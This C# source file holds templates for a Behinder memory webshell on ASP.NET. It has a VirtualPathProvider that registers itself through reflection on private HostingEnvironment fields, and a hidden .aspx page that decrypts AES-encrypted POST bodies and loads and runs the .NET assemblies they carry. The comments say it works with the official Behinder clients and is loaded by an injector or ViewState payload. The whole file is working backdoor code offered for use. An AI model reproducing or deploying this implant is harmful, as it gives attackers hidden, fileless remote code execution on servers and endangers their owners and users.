namespace NMG.Templates;

/// <summary>
/// Behinder (aprnet/aspx, TransProtocol id=28 "default_aes") memory shell served through a
/// VirtualPathProvider.
///
/// Why a virtual page instead of a GetCacheKey trigger: VirtualPathProvider.GetCacheKey is
/// only consulted while a page is being compiled, so it cannot intercept ordinary requests.
/// Serving a virtual .aspx gives every request a real handler to run.
///
/// Why the page carries Encrypt/Decrypt: the Behinder payload DLLs (Echo.dll, Cmd.dll, ...)
/// expose type "U" and resolve the cipher helpers reflectively on the host page. If the page
/// does not declare both, "U" falls back to writing raw ciphertext and the client cannot
/// parse the response (empirically: connection succeeds, every operation returns empty).
///
/// Protocol (verified end-to-end with the official Behinder 4.07 / 4.1 clients):
///   request  body = Base64(AES-128-ECB-PKCS7(UTF8(md5(password)[0:16]), DLL + "~~~~~~" + frame))
///   response body = Base64(AES-128-ECB-PKCS7(same key, '{"status":"..","msg":".."}'))
/// </summary>
public static class BehinderPageTemplate
{
    /// <summary>
    /// Registrar: registers a VirtualPathProvider that serves the embedded Behinder page
    /// at {{VIRTUAL_PATH}}. Compiled into the DLL that the aspx injector / ViewState payload loads.
    /// </summary>
    public const string RegistrarSource = """
        using System;
        using System.Collections;
        using System.Text;
        using System.Web;
        using System.Web.Hosting;

        namespace {{NAMESPACE}}
        {
            public class {{CLASSNAME}} : VirtualPathProvider
            {
                // Behinder connection password; the AES key is UTF8(md5(password)[0:16]).
                public string password = {{PASSWORD}};
                // App-relative prefix this provider owns, e.g. /App_Data/abc123
                private static readonly string VirtualDir = {{VIRTUAL_PATH}};
                private static string _pageSource;
                public static bool load = false;

                // Behinder aspx protocol (id=28 default_aes): Base64 -> AES-128-ECB/PKCS7
                public static byte[] Decrypt(byte[] data)
                {
                    string key = {{KEY}};
                    data = Convert.FromBase64String(Encoding.UTF8.GetString(data));
                    System.Security.Cryptography.RijndaelManaged aes =
                        new System.Security.Cryptography.RijndaelManaged();
                    aes.Mode = System.Security.Cryptography.CipherMode.ECB;
                    aes.Key = Encoding.UTF8.GetBytes(key);
                    aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                    return aes.CreateDecryptor().TransformFinalBlock(data, 0, data.Length);
                }

                // AES-128-ECB/PKCS7 -> Base64 bytes (the client Base64-decodes before decrypting)
                public static byte[] Encrypt(byte[] data)
                {
                    string key = {{KEY}};
                    System.Security.Cryptography.RijndaelManaged aes =
                        new System.Security.Cryptography.RijndaelManaged();
                    aes.Mode = System.Security.Cryptography.CipherMode.ECB;
                    aes.Key = Encoding.UTF8.GetBytes(key);
                    aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                    return Encoding.UTF8.GetBytes(Convert.ToBase64String(
                        aes.CreateEncryptor().TransformFinalBlock(data, 0, data.Length)));
                }

                static {{CLASSNAME}}()
                {
                    try
                    {
                        {{CLASSNAME}} vpp = new {{CLASSNAME}}();
                        bool registered = false;

                        // Method 1: official API (works during application start)
                        try
                        {
                            System.Reflection.MethodInfo registerMethod = typeof(HostingEnvironment).GetMethod(
                                "RegisterVirtualPathProviderInternal",
                                System.Reflection.BindingFlags.NonPublic |
                                System.Reflection.BindingFlags.Instance |
                                System.Reflection.BindingFlags.Static |
                                System.Reflection.BindingFlags.InvokeMethod);
                            if (registerMethod != null)
                            {
                                registerMethod.Invoke(null, new object[] { vpp });
                                registered = true;
                            }
                        }
                        catch (Exception) { }

                        // Method 2: replace the internal field, chaining Previous ourselves
                        if (!registered)
                        {
                            System.Reflection.FieldInfo vppField = typeof(HostingEnvironment).GetField(
                                "_virtualPathProvider",
                                System.Reflection.BindingFlags.NonPublic |
                                System.Reflection.BindingFlags.Instance |
                                System.Reflection.BindingFlags.Static);
                            if (vppField != null)
                            {
                                System.Reflection.FieldInfo envField = typeof(HostingEnvironment).GetField(
                                    "_theHostingEnvironment",
                                    System.Reflection.BindingFlags.NonPublic |
                                    System.Reflection.BindingFlags.Static);
                                if (envField != null)
                                {
                                    object hostingEnv = envField.GetValue(null);
                                    if (hostingEnv != null)
                                    {
                                        object oldVpp = vppField.GetValue(hostingEnv);
                                        if (oldVpp != null && !object.ReferenceEquals(oldVpp, vpp))
                                        {
                                            System.Reflection.FieldInfo prevField = typeof(VirtualPathProvider).GetField(
                                                "_previousProvider",
                                                System.Reflection.BindingFlags.NonPublic |
                                                System.Reflection.BindingFlags.Instance);
                                            if (prevField != null)
                                            {
                                                prevField.SetValue(vpp, oldVpp);
                                            }
                                        }
                                        vppField.SetValue(hostingEnv, vpp);
                                        registered = true;
                                    }
                                }
                            }
                        }

                        if (registered)
                        {
                            load = true;
                        }
                    }
                    catch (Exception) { }
                }

                public {{CLASSNAME}}() { }

                private static string PageSource
                {
                    get
                    {
                        if (_pageSource == null)
                        {
                            _pageSource = Encoding.UTF8.GetString(
                                Convert.FromBase64String({{PAGE_B64}}));
                        }
                        return _pageSource;
                    }
                }

                private static bool IsVirtual(string virtualPath)
                {
                    // ToAppRelative returns "~/up/vs2/..." for app-rooted paths, so drop the
                    // "~" prefix before comparing against the app-relative VirtualDir.
                    string checkPath = VirtualPathUtility.ToAppRelative(virtualPath).ToLowerInvariant();
                    if (checkPath.StartsWith("~"))
                    {
                        checkPath = checkPath.Substring(1);
                    }
                    string dir = VirtualDir.ToLowerInvariant();
                    return checkPath == dir || checkPath.StartsWith(dir + "/", StringComparison.Ordinal);
                }

                public override bool FileExists(string virtualPath)
                {
                    return IsVirtual(virtualPath) || Previous.FileExists(virtualPath);
                }

                public override bool DirectoryExists(string virtualDir)
                {
                    return IsVirtual(virtualDir) || Previous.DirectoryExists(virtualDir);
                }

                public override VirtualFile GetFile(string virtualPath)
                {
                    if (IsVirtual(virtualPath))
                    {
                        return new ShellFile(virtualPath, PageSource);
                    }
                    return Previous.GetFile(virtualPath);
                }

                public override VirtualDirectory GetDirectory(string virtualDir)
                {
                    if (IsVirtual(virtualDir))
                    {
                        return new ShellDirectory(virtualDir);
                    }
                    return Previous.GetDirectory(virtualDir);
                }

                public override System.Web.Caching.CacheDependency GetCacheDependency(
                    string virtualPath, IEnumerable virtualPathDependencies, DateTime utcStart)
                {
                    if (IsVirtual(virtualPath))
                    {
                        // Constant dependency: the virtual page never changes on disk.
                        return new System.Web.Caching.CacheDependency(@"c:\");
                    }
                    return Previous.GetCacheDependency(virtualPath, virtualPathDependencies, utcStart);
                }

                public class ShellFile : VirtualFile
                {
                    private readonly string _source;
                    public ShellFile(string virtualPath, string source) : base(virtualPath)
                    {
                        _source = source;
                    }
                    public override System.IO.Stream Open()
                    {
                        return new System.IO.MemoryStream(Encoding.UTF8.GetBytes(_source));
                    }
                }

                public class ShellDirectory : VirtualDirectory
                {
                    public ShellDirectory(string virtualDir) : base(virtualDir) { }
                    public override IEnumerable Children { get { return new ArrayList(); } }
                    public override IEnumerable Directories { get { return new ArrayList(); } }
                    public override IEnumerable Files { get { return new ArrayList(); } }
                }
            }
        }
        """;

    /// <summary>
    /// The page served from memory. It must declare both Encrypt and Decrypt: the Behinder
    /// payload DLL reflects them off the host page. {{KEY}} is the 16-char AES key.
    /// </summary>
    public const string PageSource = """
        <%@ Page Language="C#" EnableSessionState="True" %><%@ Import Namespace="System.Reflection" %><%@ Import Namespace="System.Text" %>
        <script runat="server">
            // Behinder clients use two different wire formats for aspx:
            //   legacy / GUI "默认"  : raw AES-CBC/PKCS7 (IV=key), no Base64  [TransProtocol id=-1]
            //   default_aes (id=28)  : Base64( AES-128-ECB/PKCS7 )
            // Keys also differ: id=28 hardcodes "rebeyond"'s md5, customized uses md5(pass)[0:16].
            // Try every (format, key) pair; the winner is remembered in the Session for "U".
            private static readonly string[] Keys = new string[] { {{KEY}}, "e45e329feb5d925b" };
            private const string SESSION_KEY = "bkey";
            private const string SESSION_MODE = "bmode";

            private static byte[] Cipher(string key, byte[] data, bool encrypt, bool cbc)
            {
                System.Security.Cryptography.RijndaelManaged aes = new System.Security.Cryptography.RijndaelManaged();
                byte[] k = Encoding.UTF8.GetBytes(key);
                aes.Mode = cbc ? System.Security.Cryptography.CipherMode.CBC
                               : System.Security.Cryptography.CipherMode.ECB;
                aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                if (cbc)
                {
                    return aes.CreateEncryptor(k, k).TransformFinalBlock(data, 0, data.Length);
                }
                return aes.CreateEncryptor(k, null).TransformFinalBlock(data, 0, data.Length);
            }

            private static byte[] CbcDecrypt(string key, byte[] data)
            {
                byte[] k = Encoding.UTF8.GetBytes(key);
                System.Security.Cryptography.RijndaelManaged aes = new System.Security.Cryptography.RijndaelManaged();
                aes.Mode = System.Security.Cryptography.CipherMode.CBC;
                aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                return aes.CreateDecryptor(k, k).TransformFinalBlock(data, 0, data.Length);
            }

            private static byte[] EcbDecrypt(string key, byte[] data)
            {
                // id=28: the ciphertext is Base64 text before decryption.
                data = Convert.FromBase64String(Encoding.UTF8.GetString(data));
                byte[] k = Encoding.UTF8.GetBytes(key);
                System.Security.Cryptography.RijndaelManaged aes = new System.Security.Cryptography.RijndaelManaged();
                aes.Mode = System.Security.Cryptography.CipherMode.ECB;
                aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                return aes.CreateDecryptor(k, null).TransformFinalBlock(data, 0, data.Length);
            }

            private byte[] Decrypt(byte[] data)
            {
                System.Exception last = null;
                foreach (string key in Keys)
                {
                    // legacy first: the GUI's default mode, and it needs no Base64 decode
                    foreach (bool cbc in new bool[] { true, false })
                    {
                        try
                        {
                            byte[] plain = cbc ? CbcDecrypt(key, data) : EcbDecrypt(key, data);
                            Session[SESSION_KEY] = key;
                            Session[SESSION_MODE] = cbc ? "cbc" : "ecb";
                            return plain;
                        }
                        catch (System.Exception ex) { last = ex; }
                    }
                }
                throw last;
            }

            private byte[] Encrypt(byte[] data)
            {
                // "U" resolves this reflectively during the same request, after Decrypt has
                // recorded key and mode; falling back keeps it usable on its own.
                string key = (Session[SESSION_KEY] as string) ?? {{KEY}};
                bool cbc = !"ecb".Equals(Session[SESSION_MODE] as string);
                byte[] cipher = Cipher(key, data, true, cbc);
                if (cbc)
                {
                    return cipher;   // legacy: raw ciphertext
                }
                return Encoding.UTF8.GetBytes(Convert.ToBase64String(cipher));
            }
        </script>
        <%
        if (Request.HttpMethod == "POST")
        {
            try
            {
                byte[] body = Request.BinaryRead(Request.ContentLength);
                // Decrypt records the winning key in Session["k"]; "U" re-decrypts the body
                // from Session[0], and Encrypt reads the same entry.
                byte[] plain = Decrypt(body);
                Assembly.Load(plain).CreateInstance("U").Equals(this);
            }
            catch (Exception) { }
        }
        %>
        """;
}
